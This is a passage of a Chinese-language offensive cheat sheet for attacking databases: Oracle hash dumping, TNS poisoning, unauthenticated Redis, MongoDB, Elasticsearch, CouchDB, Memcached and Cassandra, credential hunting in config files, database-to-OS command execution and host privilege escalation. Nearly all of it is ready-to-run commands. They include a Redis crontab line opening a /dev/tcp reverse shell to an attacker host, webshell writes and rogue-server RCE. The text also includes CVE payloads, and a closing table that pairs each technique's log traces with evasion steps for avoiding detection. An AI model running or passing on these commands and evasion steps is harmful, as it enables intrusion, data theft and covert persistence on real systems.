SELECT name, password FROM sys.user$ WHERE type# = 1;    -- 10g/11g DES 验证符
SELECT name, spare4, opasswd FROM sys.user$;             -- S: 段 SHA1+SHA1，T: 段更强
SELECT * FROM dba_role_privs WHERE grantee NOT IN ('SYS','SYSTEM');
SELECT * FROM dba_sys_privs WHERE privilege LIKE '%ANY%' ORDER BY grantee;
```
```bash
john --format=oracle11 hashes.txt
hashcat -m 11200 ora11.txt rockyou.txt      # 11g S: 段
hashcat -m 3100  ora10.txt rockyou.txt      # 10g H: 段
```
**判据**：`dba_users_with_defpwd` 有行 = 直接默认口令登（`scott/tiger`、`system/manager`、`dbsnmp/dbsnmp`）；散列解出 = 同口令打监听器与同段主机。`ORA-00942 table or view does not exist` = 无 `SELECT ANY DICTIONARY`，先按第 19 条提权再读。
### 22. TNS 监听器：`tnscmd` / `lsnrctl` 无认证，TNS 投毒
**前置**：1521 可达；监听器未设 `PASSWORD_LISTENER`/`ADMIN_RESTRICTIONS`（12c 起 `SET` 类命令默认本地限制，`STATUS`/`VERSION` 远程仍可读）。
```bash
tnscmd10g version -h [TGT]; tnscmd10g status -h [TGT]; tnscmd10g services -h [TGT]
lsnrctl status [TGT]; lsnrctl version [TGT]
printf 'set current_listener [TGT]\nstatus\nservices\nexit\n' | lsnrctl
python2 tnspoison.py -s [TGT] -d [LHOST] -p 1521 --sid-plus    # CVE-2012-1675
tcpdump -i eth0 -A 'tcp port 1521' -w tns.pcap                 # 应用重连时口令明文落包
```
**判据**：`tnscmd10g status` 回 `STATUS of the LISTENER ... Version TNSLSNR for Linux: Version 11.2.0.4.0` = 无认证可读，版本号直接对上 CVE 面；`services` 列出全部 SID/服务名 = 拿到实例清单。`TNS-12541 no listener` = 端口错或防火墙；`TNS-01190` = 命令被远程限制，只剩投毒路。

## 五、NoSQL 与搜索
### 23. Redis：无认证 → 写 SSH key / webshell / crontab；主从复制 RCE
**前置**：6379 可达且无 `requirepass` 或 `protected-mode no`；`CONFIG SET dir/dbfilename` 未被 `rename-command` 摘掉；Redis 7 需 `enable-protected-configs yes` 才能改 `dir`/`dbfilename`。
```bash
redis-cli -h [TGT] --no-auth-warning info server | head -5
redis-cli -h [TGT] --no-auth-warning config get dir
redis-cli -h [TGT] --no-auth-warning config get dbfilename
redis-cli -h [TGT] --no-auth-warning config get requirepass
redis-cli -h [TGT] --no-auth-warning config set dir /var/www/html
redis-cli -h [TGT] --no-auth-warning config set dbfilename x.php
redis-cli -h [TGT] --no-auth-warning set x '<?php system($_GET["c"]); ?>' ; redis-cli -h [TGT] --no-auth-warning save
```
```bash
ssh-keygen -t ed25519 -f ./rk -N '' && (echo; echo; cat rk.pub; echo; echo) > rk.txt
redis-cli -h [TGT] --no-auth-warning -x set k < rk.txt
redis-cli -h [TGT] --no-auth-warning config set dir /root/.ssh
redis-cli -h [TGT] --no-auth-warning config set dbfilename authorized_keys
redis-cli -h [TGT] --no-auth-warning save && ssh -i rk root@[TGT]
redis-cli -h [TGT] --no-auth-warning config set dir /var/spool/cron
redis-cli -h [TGT] --no-auth-warning config set dbfilename root
redis-cli -h [TGT] --no-auth-warning set x "\n\n* * * * * bash -c 'bash -i >& /dev/tcp/[LHOST]/[LPORT] 0>&1'\n\n"
redis-cli -h [TGT] --no-auth-warning save      # Debian 系目录为 /var/spool/cron/crontabs
```
```bash
git clone https://github.com/n0b0dyCN/RedisModules-ExecuteCommand && cd RedisModules-ExecuteCommand && make
python3 redis-rogue-server.py --rhost [TGT] --rport 6379 --lhost [LHOST] --lport 21000
redis-cli -h [TGT] --no-auth-warning slaveof [LHOST] 21000
redis-cli -h [TGT] --no-auth-warning config set dir /tmp/ && redis-cli -h [TGT] --no-auth-warning config set dbfilename exp.so
redis-cli -h [TGT] --no-auth-warning module load /tmp/exp.so
redis-cli -h [TGT] --no-auth-warning slaveof no one
redis-cli -h [TGT] --no-auth-warning system.exec 'id'
redis-cli -h [TGT] --no-auth-warning system.rev [LHOST] [LPORT]
```
**判据**：`info server` 回 `redis_version` = 无认证成立；`config get dir` 有返回值 = `CONFIG` 未被禁，三条写路全可走；`save` 回 `OK` 且目标路径文件出现 = 写入成功。`NOAUTH Authentication required` = 有口令，试 `-a [PW]`；`ERR Changing directory: Permission denied` = 目录不可写，换 `/tmp` + 主从；`ERR unknown command 'config'` = 被摘，只剩主从；`ERR MODULE command not allowed` = 7.x 保护，先 `config set enable-module-command yes`。
### 24. MongoDB：无认证全库导出、`$where` JS 注入、`db.eval`
**前置**：27017 可达且未开 `--auth`；或已握低权账号；`$where` 注入要应用把输入拼进查询对象。
```bash
mongosh "mongodb://[TGT]:27017" --quiet --eval 'db.version(); db.adminCommand({listDatabases:1})' ; mongosh "mongodb://[TGT]:27017/admin" --quiet --eval 'db.getUsers(); db.runCommand({connectionStatus:1})'
mongodump --host [TGT] --port 27017 --out ./dump --gzip
mongodump --uri "mongodb://[U]:[PW]@[TGT]:27017/?authSource=admin" --out ./dump
mongosh "mongodb://[TGT]:27017" --quiet --eval 'db.adminCommand({listDatabases:1}).databases.forEach(function(d){print(d.name+" -> "+db.getSiblingDB(d.name).getCollectionNames())})'
```
```javascript
use admin; db.system.users.find().pretty();
use app;   db.users.find({}, {username:1, password:1, email:1}).limit(20).pretty();
db.getCollectionNames().forEach(c => print(c, db[c].countDocuments()));
db.users.find({$where: "this.username=='admin' && this.password.match(/^a/)"});      // 布尔盲注
db.users.find({$where: "if(this.username=='admin'){sleep(5000);} return true;"});      // 时间盲注
db.system.js.save({_id:"f", value:function(){return db.version();}});                  // 3.0 前
db.eval("function(){ return db.version(); }");                                         // 4.2 起已移除
```
**判据**：`listDatabases` 返回库清单 = 无认证成立，直接 `mongodump`；`db.getUsers()` 返回凭据文档 = 拿到全库账号（`db.system.users` 的 `credentials` 段可离线爆破）。`$where` 注入的判据是响应差异（真/假分支条数不同）或 5 秒延迟。`unauthorized` = 开了 `--auth`，转第 29 条找连接串；`not authorized on admin` = 低权账号，改打业务库。
### 25. Elasticsearch：无认证读全索引 + `script_fields` 动态脚本 RCE
**前置**：9200 可达且无 `xpack.security`；老版本（1.x）`script.disable_dynamic: false`；或 2.x 前 Groovy 沙箱未修。
```bash
curl -s http://[TGT]:9200/
curl -s 'http://[TGT]:9200/_cat/indices?v'; curl -s 'http://[TGT]:9200/_cat/nodes?v'
curl -s 'http://[TGT]:9200/_all/_search?size=500&pretty' -o dump.json
curl -s 'http://[TGT]:9200/_all/_search?q=password&size=100&pretty'
curl -s 'http://[TGT]:9200/_all/_search?q=AKIA&size=50&pretty'
```
```bash
# CVE-2014-3120：ES <= 1.1.3，MVEL 动态脚本
curl -s -XPOST 'http://[TGT]:9200/_search?pretty' -H 'Content-Type: application/json' -d '{
 "size":1,"script_fields":{"x":{"script":"java.lang.Math.class.forName(\"java.lang.Runtime\").getRuntime().exec(\"id\").getText()"}}}'
# CVE-2015-1427：ES 1.3.0-1.3.7 / 1.4.0-1.4.2，Groovy 沙箱逃逸
curl -s -XPOST 'http://[TGT]:9200/_search?pretty' -H 'Content-Type: application/json' -d '{
 "size":1,"script_fields":{"x":{"lang":"groovy","script":"java.lang.Math.class.forName(\"java.lang.Runtime\").getRuntime().exec(\"id\").getText()"}}}'
# 回显取文件
curl -s -XPOST 'http://[TGT]:9200/_search?pretty' -d '{
 "size":1,"script_fields":{"x":{"lang":"groovy","script":"new String(java.lang.Math.class.forName(\"java.lang.Runtime\").getRuntime().exec(\"cat /etc/passwd\").getInputStream().readAllBytes())"}}}'
```
**判据**：`curl /` 回 `"tagline":"You Know, for Search"` 与 `"number":"1.1.3"` = 无认证且版本命中 CVE；`script_fields` 返回命令输出 = RCE。`script_lang not supported [groovy]` = 该版本不支持或已关动态脚本，转 `_snapshot` 路径穿越或直接拖库；`security_exception` = 7.x+ 开了认证，找 `elastic` 默认口令或第 29 条的连接串。
### 26. Memcached：无认证 `stats` 泄露 + UDP 反射放大
**前置**：11211 可达（TCP 读键，UDP 做放大）；无 SASL。
```bash
printf 'stats\r\nquit\r\n' | timeout 5 nc [TGT] 11211
printf 'stats items\r\nquit\r\n' | timeout 5 nc [TGT] 11211
printf 'stats cachedump 1 100\r\nquit\r\n' | timeout 5 nc [TGT] 11211
printf 'get session:abc123\r\nquit\r\n' | timeout 5 nc [TGT] 11211
memcstat --servers=[TGT]; memcdump --servers=[TGT]; perl memcached-tool [TGT]:11211 dump
python3 -c "import socket;s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM);s.sendto(b'stats\r\n',('[TGT]',11211));print(len(s.recvfrom(65535)[0]))"
```
**判据**：`STAT version 1.4.15` 起头 = 无认证；`STAT items:1:number` 有值 = 有数据可枚举；`cachedump` 出键名 = 可逐键 `get`，`session:` 前缀里常带用户名与角色。放大判据：`stats` 响应 ≥ 1 KB 而请求 8 字节（倍数 100~5000），`STAT bytes` 越大越肥。`CLIENT_ERROR` = 协议对但被限；无响应 = 只开 UDP。
### 27. CouchDB：`_all_dbs` 无认证 + `_config` 写 → 查询服务器 RCE
**前置**：5984 可达且处于 admin party（`_users` 无管理员）；1.x/2.x 的 query server 可写。
```bash
curl -s http://[TGT]:5984/ ; curl -s http://[TGT]:5984/_all_dbs
curl -s http://[TGT]:5984/_users/_all_docs ; curl -s http://[TGT]:5984/_config
curl -s "http://[TGT]:5984/[DB]/_all_docs?include_docs=true&limit=100"
for db in $(curl -s http://[TGT]:5984/_all_dbs | tr -d '[]"' | tr ',' ' '); do curl -s "http://[TGT]:5984/$db/_all_docs?include_docs=true" >> couch_$db.json; done
curl -s -XPUT http://[TGT]:5984/_users/org.couchdb.user:x -H 'Content-Type: application/json' -d '{"type":"user","name":"x","roles":["_admin"],"roles":[],"password":"[PW]"}'   # CVE-2017-12635
curl -s -XPUT http://[TGT]:5984/_config/query_server_config/reduce_limit -d '"false"'    # CVE-2017-12636
curl -s -XPUT http://[TGT]:5984/test/_design/x -H 'Content-Type: application/json' -d '{"views":{"v":{"map":"function(doc){emit(1,1)}","reduce":"function(k,v){var p=require(\"child_process\");return p.execSync(\"id\").toString()}"}}}'
curl -s -XPOST http://[TGT]:5984/test/_design/x/_view/v
```
**判据**：`_all_dbs` 回库名数组且 `_config` 回 `{"couchdb":{...},"log":{...}}` = admin party，全部可写；`_design` 落成功 + `_view` 响应带命令输出 = RCE。`{"error":"unauthorized"}` = 已设 admin，用 `_users` 散列爆破；`{"error":"forbidden"}` = 只读账号。
### 28. Cassandra：9042 无认证 CQL
**前置**：`authenticator: AllowAllAuthenticator`（默认）；9042 可达；`system_auth` 复制因子未改。
```bash
cqlsh [TGT] 9042
cqlsh [TGT] 9042 -e "SELECT cluster_name, release_version, data_center FROM system.local;"
cqlsh [TGT] 9042 -e "DESCRIBE KEYSPACES;"
cqlsh [TGT] 9042 -e "SELECT * FROM system_auth.roles;"
cqlsh [TGT] 9042 -e "SELECT * FROM system_schema.tables;" > tables.txt
cqlsh [TGT] 9042 -e "COPY [KS].[TB] TO '/tmp/[KS]_[TB].csv' WITH HEADER = TRUE;" ; cqlsh [TGT] 9042 -e "SELECT * FROM [KS].[TB] LIMIT 200;"
nodetool -h [TGT] -p 7199 status; nodetool -h [TGT] -p 7199 describering [KS]
```
**判据**：`cqlsh` 不带账号直接出 `Connected to [cluster] at [TGT]:9042` = 无认证；`system_auth.roles` 能读 = 拿到角色名与 `salted_hash`（`cassandra/cassandra` 常命中）；`release_version` 用于核对 CVE 面。`AuthenticationFailed` = 开了 `PasswordAuthenticator`，转第 29 条；9042 无响应但 7199 通 = 走 JMX 面。

## 六、数据库横向与凭据
### 29. 配置文件的连接串：落点、正则、判据
**前置**：应用主机的文件读或命令执行；或已拿 web 侧任意文件读。
```bash
grep -rInE '(jdbc:[a-z0-9]+|mysql|postgres(ql)?|mongodb(\+srv)?|redis|sqlserver|amqp)://[^"'"'"' ]+' /var/www /opt /srv /home 2>/dev/null | head -50
grep -rInE '(password|passwd|pwd|secret|db_pass|DB_PASSWORD)[[:space:]]*[=:][[:space:]]*["'"'"']?[^"'"'"'[:space:],}]{3,}' /var/www --include='*.php' --include='*.env*' --include='*.yml' --include='*.json' --include='*.properties' --include='*.conf' 2>/dev/null | grep -viE 'example|sample|placeholder|changeme|xxx'
cat /var/www/html/wp-config.php | grep -E "DB_(NAME|USER|PASSWORD|HOST)"
cat /var/www/html/.env /var/www/html/.env.local /opt/app/config/database.yml /opt/app/config/settings.py 2>/dev/null
cat /opt/app/application.properties /opt/app/application.yml /opt/app/appsettings.json 2>/dev/null
cat /usr/share/phpmyadmin/config.inc.php 2>/dev/null | grep -E "host|user|password"
cat /etc/my.cnf /etc/mysql/my.cnf /root/.my.cnf ~/.pgpass 2>/dev/null
docker inspect $(docker ps -q) 2>/dev/null | grep -iE 'PASSWORD|MYSQL_ROOT|POSTGRES_'
```
```powershell
findstr /s /i /m "connectionString" C:\inetpub\wwwroot\*.config
reg query "HKLM\SOFTWARE\Microsoft\Microsoft SQL Server" /s /f "Password" 2>nul
Get-ChildItem C:\ -Recurse -Include *.config,*.json,*.ini -ErrorAction SilentlyContinue | Select-String -Pattern 'Password=|pwd=|User Id=' | Select-Object -First 40
```
**判据**：拿到形如 `Server=10.x;Database=app;User Id=sa;Password=...` 或 `DB_PASSWORD=...` 的**完整键值对**即算命中，立刻用第 30 条验证连通，再决定本卡走哪节。判据不是「文件里有 password 字样」，而是**客户端能连上**。命中率排序：`.env` > `wp-config.php` > `application.properties`/`yml` > `web.config` > `docker inspect` > `/root/.my.cnf`、`~/.pgpass`。
### 30. 命令行客户端：免交互、批处理、静默
**前置**：目标机或攻击机有对应客户端；能出网或能带单文件上去（`mysql`/`psql`/`sqlcmd`/`redis-cli`/`mongosh` 均单文件可跑）。
```bash
mysql -h [TGT] -u [U] -p'[PW]' -D [DB] --batch --raw --skip-column-names -e "select user,host from mysql.user" > out.tsv
printf '[client]\nuser=[U]\npassword=[PW]\nhost=[TGT]\n' > /tmp/my.cnf && chmod 600 /tmp/my.cnf && mysql --defaults-extra-file=/tmp/my.cnf -e "select 1"
sqlcmd -S [TGT],1433 -U sa -P '[PW]' -Q "set nocount on; select @@version" -h -1 -W
sqlcmd -S [TGT] -U sa -P '[PW]' -i q.sql -o out.txt -b ; sqlcmd -S [TGT] -E -Q "select 1"
impacket-mssqlclient '[DOM]/[U]:[PW]@[TGT]' -windows-auth
impacket-mssqlclient sa:'[PW]'@[TGT] -q "EXEC xp_cmdshell 'whoami'"
PGPASSWORD='[PW]' psql -h [TGT] -U [U] -d [DB] -Atc "select version()"
PGPASSWORD='[PW]' psql "postgresql://[U]:[PW]@[TGT]:5432/[DB]?sslmode=disable" -Atc "select 1"
psql -h [TGT] -U [U] -c "\copy (select * from t) to stdout csv header" > t.csv
redis-cli -h [TGT] -a '[PW]' --no-auth-warning --scan --pattern '*' | head -100
mongosh "mongodb://[U]:[PW]@[TGT]:27017/[DB]?authSource=admin" --quiet --eval 'db.getCollectionNames()'
mongoexport --uri "mongodb://[U]:[PW]@[TGT]:27017/[DB]" -c users --type json -o users.json
cqlsh -u [U] -p '[PW]' [TGT] 9042 -e "SELECT * FROM ks.tb LIMIT 10;"
```
**判据**：退出码 0 + 预期行数 = 连通且权限够；`-e`/`-Q`/`-c` 全走单发模式，脚本里不留交互等待。`ERROR 1045 Access denied` = 口令或 host 白名单；`Msg 18456` = 登录失败（看 state 判口令错还是库不存在）；`FATAL: no pg_hba.conf entry` = 客户端 IP 不在白名单，转第 17 条；`NOAUTH`/`unauthorized` = 需口令，回第 29 条找。
### 31. 从数据库跳 OS：各库「命令执行 + 文件写」能力对照
| 库 | 原生命令执行 | 前置（缺一不可） | 文件写 | 前置 |
|---|---|---|---|---|
| MySQL/MariaDB | UDF `sys_eval`/`sys_exec` | `FILE`+`SUPER`、`plugin_dir` 可写、ABI 匹配 | `INTO OUTFILE`/`DUMPFILE` | `FILE`、`secure_file_priv` 放行、目录可写、文件不存在 |
| MySQL/MariaDB | `general_log_file` 写马 | `SUPER`/`SYSTEM_VARIABLES_ADMIN`、目录可写 | 日志落盘 | `log_output=FILE` |
| MSSQL | `xp_cmdshell` | `sysadmin`、`show advanced options` 可改 | `BULK INSERT`/`OPENROWSET` 读 | `ADMINISTER BULK OPERATIONS` |
| MSSQL | CLR `CREATE ASSEMBLY` | `sysadmin`、`clr enabled=1`、`TRUSTWORTHY` 或签名 | 写靠 `xp_cmdshell`/OLE/`bcp` | 同上 |
| MSSQL | OLE `sp_OACreate`+`WScript.Shell` | `sysadmin`、`Ole Automation Procedures=1` | ADODB.Stream `SaveToFile` | 目录可写 |
| MSSQL | Agent 作业 `sp_add_job`+`sp_start_job` | `SQLAgentOperatorRole` 或 `sysadmin` | 作业步骤内 `echo` | 能建作业 |
| PostgreSQL | `COPY ... TO/FROM PROGRAM` | 9.3+、`superuser`/`pg_execute_server_program` | `COPY TO '/path'` | `superuser`/`pg_write_server_files` |
| PostgreSQL | PL/Python、PL/Perl | `superuser`、扩展已装 | `lo_export` | `superuser` |
| PostgreSQL | 自编 `.so` + `LANGUAGE C` | `superuser`、架构匹配 | `pg_read_file` 读 | `superuser`/`pg_read_server_files` |
| Oracle | Java 存储过程 | `CREATE PROCEDURE`、`JAVA_ADMIN`、JVM 组件 | `UTL_FILE` | `EXECUTE` on `UTL_FILE`、目录对象可写 |
| Oracle | `DBMS_SCHEDULER` 外部作业 | `CREATE JOB`、`CREATE EXTERNAL JOB` | `DBMS_LOB` 写 | 目录对象 + `BFILENAME` |
| Redis | `MODULE LOAD` 自定义模块 | 4.0+、可写目录、`enable-module-command` | `CONFIG SET dir/dbfilename`+`SAVE` | 未被 `rename-command` 摘、目录可写 |
| MongoDB | 无原生；`system.js` 只跑 JS 不落 OS | — | 无原生写 | — |
| Elasticsearch | 动态脚本（≤1.4.2）`script_fields` | `script.disable_dynamic: false` | `_snapshot` 路径穿越 | 仓库路径可写 |
| CouchDB | query server `reduce` 内 `require('child_process')` | admin party、`_config` 可写 | `_config` 写 | admin |
| Cassandra | `nodetool`/JMX | 7199 开放、无 JMX 口令 | `COPY ... TO` 服务端路径 | 服务账号可写 |
**判据**：任一行「前置」全满足 = 该行可用；逐行按前面各条判据验证。选路顺序按缺口走：`xp_cmdshell` 关着时 MSSQL 走 CLR/OLE/Agent，MySQL `FILE` 被限死时走日志写马，PG 无 `superuser` 时走第 17 条的 `pg_hba.conf` 可写。
### 32. 数据库主机的提权：服务账号权限面
**前置**：已从库内拿到 OS 命令执行（第 31 条任一行成立）。
```bash
ps -eo pid,user,args | grep -Ei 'mysqld|postgres|oracle|redis|mongod|cassandra|elastic' | grep -v grep
id mysql; id postgres; id oracle; id redis
getent group | grep -Ei 'dba|oinstall|mysql|postgres|sudo|adm'
sudo -l -U postgres 2>/dev/null
find / -xdev -perm -4000 -type f 2>/dev/null; getcap -r / 2>/dev/null
ls -l /etc/mysql/my.cnf /etc/postgresql/*/main/pg_hba.conf 2>/dev/null
systemctl cat mysql | grep -E 'ExecStart|User|WorkingDirectory'
ls -ld $ORACLE_HOME/bin/oracle && cp $ORACLE_HOME/bin/oracle /tmp/bak    # oinstall 组可写即可替换
```
```powershell
EXEC xp_cmdshell 'whoami /priv';
EXEC xp_cmdshell 'whoami /groups';
EXEC xp_cmdshell 'wmic service where name="MSSQLSERVER" get startname,pathname';
```
```bash
PrintSpoofer.exe -i -c "cmd /c whoami"      # SeImpersonatePrivilege
GodPotato.exe -cmd "cmd /c whoami"
reg save HKLM\SAM C:\Windows\Temp\sam.hiv && reg save HKLM\SYSTEM C:\Windows\Temp\sys.hiv    # SeBackupPrivilege
impacket-secretsdump -sam sam.hiv -system sys.hiv LOCAL
```
**判据**：`whoami /priv` 里 `SeImpersonatePrivilege` 为 `Enabled` = PrintSpoofer 系列直接 SYSTEM；`SeBackupPrivilege` = `reg save` 出 SAM 解本地管理员；`id postgres` 在 `sudo` 组或 `sudo -l` 有免密项 = `sudo -i` 即 root；`oracle` 在 `oinstall`/`dba` 组 = `$ORACLE_HOME` 全局可写，提权与持久化同时成立。MSSQL 的 `NT Service\MSSQLSERVER` 是虚拟账号，令牌默认带 `SeImpersonate`，这是 MSSQL 主机最常见的 SYSTEM 路径。

## 七、检测对照：每个手法落在哪条日志上

| # | 手法 | 数据库日志源 | 特征 | 规避 |
|---|---|---|---|---|
| 1 | MySQL UDF | `general_log`、`mysql.func` 表、`plugin_dir` 的 inotify/auditd | `CREATE FUNCTION ... SONAME`、`plugin_dir` 下新增 `.so` | 日志写马代替 UDF；`.so` 名仿 `ha_*.so`；用完 `DROP FUNCTION`+删文件 |
| 2 | `INTO OUTFILE` | `general_log`（语句全量）、`audit_log` 插件 | `INTO OUTFILE`/`DUMPFILE` 到 webroot 或 `.ssh`，随后 web 访问新文件 | 写 `.user.ini`/`.htaccess` 而非明马；落点选应用自带上传目录 |
| 3 | `LOAD_FILE` | `general_log`、`performance_schema.events_statements_history` | 单条含绝对路径的 `SELECT LOAD_FILE`，其后无写操作 | 只读单文件；拆 `SUBSTRING` 分段并混入正常查询 |
| 4 | 日志写马 | `general_log`/`slow_query_log` 文件本身、`SET GLOBAL` 语句 | 运行期 `SET GLOBAL general_log_file` 指向 webroot、`long_query_time=0` | 用慢日志变体；文件名带正常扩展；完事改回 |
| 5 | 认证绕过 | `error.log` 的 `[Warning] Aborted connection`、`my.cnf` mtime | 实例重启 + `skip-grant-tables`/`init-file=`、2000 次失败后成功一次 | 用 `init-file` 不写裸 `skip-grant`；重启后 `FLUSH PRIVILEGES` 并清 cnf |
| 6 | 用户权限枚举 | `general_log`、`audit_log` 的 `QUERY` 事件 | `SELECT ... FROM mysql.user`、`SHOW GRANTS` 全量拉取、`information_schema` 大扫 | 只取需要的列；与业务查询混排；改从 `mysql.db` 侧读 |
| 7 | `xp_cmdshell` | SQL ERRORLOG、`sys.configurations`、`dllhost` 子进程 | `sp_configure 'xp_cmdshell'`、ERRORLOG 出现调用、`cmd.exe`/`powershell.exe` 父进程为 `sqlservr.exe` | 用 CLR/OLE/Agent 作业替代；命令加引号混淆；父进程伪装成 `w3wp.exe` |
| 8 | CLR 程序集 | ERRORLOG、`sys.assemblies`、`sys.dm_clr_loaded_assemblies` | `CREATE ASSEMBLY ... 0x4D5A`（MZ 头 HEX）、`clr strict security` 被改 0 | 程序集签名 + `SAFE`；复用已有可信程序集；HEX 分段写入 |
| 9 | OLE Automation | ERRORLOG、`sp_configure` 变更审计、COM 激活事件 | `sp_OACreate 'WScript.Shell'`、`WScript` 异常子进程、`Ole Automation Procedures` 由 0 变 1 | 换 `Shell.Application` COM；输出重定向到临时目录 |
| 10 | `IMPERSONATE` | `sys.server_permissions`、登录审计的 `EXECUTE AS`、`sp_addsrvrolemember` | `EXECUTE AS LOGIN='sa'`、新增 sysadmin | 用既有 sa 会话直连；改库内 `db_owner` 链不触发服务器级审计 |
| 11 | 链接服务器 | 对端 ERRORLOG、`sys.servers`、分布式事务日志 | 对端出现非预期来源登录、`sp_addlinkedserver`/`sp_addlinkedsrvlogin` | 复用已有链接服务器；用 `OPENROWSET` 免建对象 |
| 12 | `xp_dirtree`/BULK | ERRORLOG、SMB 客户端 4624（类型 3）、DNS 日志 | `\\IP\share` 形式 UNC、Responder 侧 NTLMv2、`BULK INSERT` 读 `win.ini` | 用已存在的域内共享名；`xp_fileexist` 单发；目标选内网文件服务器 |
| 13 | `COPY PROGRAM` | PG `log_statement=all`、`postgresql.log`、`pg_stat_activity` | `COPY ... TO PROGRAM`、`postgres` 起 `sh`/`bash`、反连出站 | 用 `plpython3u`（日志只记函数调用）；命令封进 `.so` 走 `LANGUAGE C` |
| 14 | `lo_import/export` | PG 日志、`pg_largeobject_metadata` 行数增长 | `lo_import`/`lo_export`、大对象表突增、`.so` 落在 `/tmp` | 分块 `lo_put`；落点选 `data_directory` 内 |
| 15 | PL/Python | PG 日志、`CREATE EXTENSION` 的 DDL 审计 | `CREATE EXTENSION plpython3u`、函数体含 `subprocess` | 建 `LANGUAGE C` 函数（DDL 只记函数名）；复用已装扩展 |
| 16 | `pg_read_file` | PG 日志、`pg_stat_statements` | `pg_read_file('/etc/...')`、`pg_ls_dir('/root')` 连发 | 只读 `data_directory` 下文件；混在备份脚本查询里 |
| 17 | `trust`/`pg_hba` | PG 日志 `FATAL: no pg_hba.conf entry` 反证、`pg_hba.conf` mtime | 不带口令连接成功、追加 `trust` 行、`pg_reload_conf()` | 改完还原 mtime；用已存在的 `trust` 网段 |
| 18 | `dblink`/`fdw` | 对端 PG 的 `connection authorized`、`pg_stat_activity` | 本机 SQL 出现 `dblink('host=...')`、对端见陌生来源 IP | 用 `postgres_fdw` 建持久链接；走应用服务器的既有连接串 |
| 19 | Oracle Java 提权 | `audit_trail`、`DBA_AUDIT_TRAIL`、监听器日志 | `dbms_java.grant_permission`、`CREATE JAVA SOURCE`、`ORA-29532` | 用 `DBMS_SCHEDULER` 外部作业；复用已有 Java 存储过程 |
| 20 | `UTL_FILE`/`DBMS_LOB` | `DBA_AUDIT_TRAIL`（`EXECUTE` on `UTL_FILE`）、`DBA_DIRECTORIES` 变更 | `FOPEN` 到 webroot、`CREATE DIRECTORY` 指向 `/etc`、`BFILENAME` 读 `passwd` | 用既有 `DATA_PUMP_DIR` 等目录对象；写 `.jsp` 而非明马 |
| 21 | 凭据读取 | `DBA_AUDIT_TRAIL` 的 `SELECT` on `SYS.USER$`、`AUDIT_SYS_OPERATIONS` | 全表 `SELECT name, spare4 FROM sys.user$`、`dba_users_with_defpwd` | 只取目标账号一行；用 `DBA_USERS.password_versions` 判定 |
| 22 | TNS 监听器 | `listener.log`、`TNS-01189`/`TNS-01190`、ADR 的 `log.xml` | `tnscmd10g status` 的空 CONNECT 包、`services` 枚举、投毒后 `TNS-12541` | `lsnrctl status` 一次即走；投毒用真实 SID 名 |
| 23 | Redis | `MONITOR`、`SLOWLOG`、`CONFIG SET` 审计、`module load` | `CONFIG SET dir/dbfilename`、`SLAVEOF`、`MODULE LOAD`、`SAVE` 后目录新增文件 | 主从复制代替 `CONFIG SET`；`module unload`；目录选 `/var/lib/redis` |
| 24 | MongoDB | `mongod` 的 `Connection accepted`、`auditLog`（企业版）、`currentOp` | 空认证连接、`listDatabases`、`mongodump` 全量 `find`、`$where` 里的 `sleep()` | 逐集合小批量；`$where` 改 `$regex` 布尔盲注 |
| 25 | Elasticsearch | `server`/`deprecation` 日志、`audit`（xpack）、`slowlog` | `script_fields` 带 `getRuntime`、`_all/_search?size=500`、`_cat/indices` | 只打目标索引；`script_fields` 改 `script_score`；分页 `size=50` |
| 26 | Memcached | `memcached -vv` 的 `get`/`stats` 行、`cmd_get` 突增 | `stats items`→`cachedump`→`get` 三步连发、UDP 大响应 | 只 `get` 应用日志里已出现的 key；避开三步连发 |
| 27 | CouchDB | `couchdb.log` 的 `_config` 变更、`_users` 写入、`os_process` 崩溃 | `_config/query_server_config` PUT、reduce 带 `require`、`_all_dbs` 遍历 | 用 `_replicator` 拉数据；`_design` 命名仿业务视图 |
| 28 | Cassandra | `system.log`、5.x `audit_log`、JMX 连接记录 | 无认证 `cqlsh`、`SELECT * FROM system_auth.roles`、`COPY ... TO` 出 CSV | 只查目标 keyspace；`COPY` 带 `LIMIT`；避开 `system_auth` 全表读 |
| 29 | 配置文件读 | `auditd` 的 `open`/`openat`、EDR 文件读事件、`bash_history` | 对 `*.env`/`wp-config.php`/`web.config` 批量 `grep`、`findstr /s` | 单文件读不批量 `grep`；用应用报错页回显配置 |
| 30 | 客户端连接 | 各库的 `connection authorized`/`login failed`、`pg_stat_activity`、`sys.dm_exec_sessions` | 新来源 IP、`program_name` 为 `mysql`/`psql`/`sqlcmd`/`impacket`、单发 `-e` 型查询 | 走应用服务器既有连接；`program_name` 伪装；限速 |
| 31 | 跳 OS 组合 | 上表全部源 + EDR 进程树 | `sqlservr.exe → cmd.exe`、`postgres → sh`、`mysqld → bash`、`oracle → /bin/sh` | 用 CLR/PL 函数在同进程内执行不起子进程；或内存执行 |
| 32 | 主机提权 | Windows 4624/4672/4688、`auditd` 的 `execve`、`sudo` 日志 | `whoami /priv` 侦察、PrintSpoofer/GodPotato 落地、`reg save HKLM\SAM`、`sudo -l` | 复用服务重启窗口；工具内存加载不走磁盘；`reg save` 落 `C:\Windows\Temp` 后删 |

**通用兜底三源**：①数据库自身 `general_log`/`audit_trail`/`log_statement`（语句级，最直接）②OS 层 `auditd`/Sysmon 的 `execve`/`ProcessCreate`（进程树，抓「数据库进程起 shell」最准）③网络层 DNS/SMB 出站（`xp_dirtree`、`LOAD_FILE` 的 UNC、`COPY PROGRAM` 反连都在这一层留痕）。三条同时干净才算规避成立，只清一条等于没清。
